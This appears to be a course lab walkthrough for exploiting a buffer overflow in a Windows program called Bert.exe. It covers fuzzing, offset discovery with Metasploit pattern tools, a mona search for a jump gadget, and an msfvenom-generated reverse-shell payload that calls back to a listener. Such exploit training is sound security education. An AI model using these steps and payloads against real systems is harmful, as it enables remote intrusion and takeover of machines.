1. Install Bert.exe on your windows device that has immunity debugger
2. Run Bert.exe from immunity debugger
3. Determine the port that Bert.exe uses (there is various ways to do so: Powershell locally, Netcat remotely, etc.)
4. Confirm this port works by running the following command on the Kali device:
```bash
nc -nv 10.0.5.51 8777
```
5. Start with the fuzzer1 from the previous assignment (Windows Buffer Overflow) and change the following lines
```bash
#...Previous code
port = 8777
prefix = 'BERT /.:/'
#...Code Continued
```

6. Now run fuzzer1 with the following:
```bash
python2 fuzzer1.py
```

7. The final Byte output from running fuzzer1 will allow you to create a pattern with the command below:
```bash
msf-pattern_create -l 5900
```

8. Copy this pattern that is output and we will be using it in our previous fuzzer2 file. In fuzzer2 remove the previous pattern and paste in this new pattern. On top of this update the port and the Prefix like we did for fuzzer1.

9. Make sure to restart bert in immunity debugger before running fuzzer2 with the following command
```bash
python2 fuzzer2.py
```

10. After running this you need to go to immunity debugger and in the **Registers (FPU)** window look for the value EIP has.

11. With this value run the following command
```bash
msf-pattern_offset -l 5900 -q 67433467
```

12. In immunity debugger run the following commands:
```
!mona config -set workingfolder C:\log\%P
```
```
!mona find -s "\xff\xe4" -m bertdll.dll
```

13. Use fuzzer5 and update it to contain the right port and update the Prefix to use BERT.

14. Restart Bert in immunity debugger

15. Run the following command to generate the payload:
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.0.5.52 LPORT=7766 -e x86/shikata_ga_nai -b "\x00\x0a\x0d" -f python
```

16. In fuzzer6 update the port and the prefix. Make sure the offset is updated as well along with the eip. Then paste in the payload that was just generated after removing the previous payload.

17. Open a netcat listener on port 7766 and make sure Bert is running then run the following fuzzer6 and you will get reverse shell access:
```
python2 fuzzer6.py
```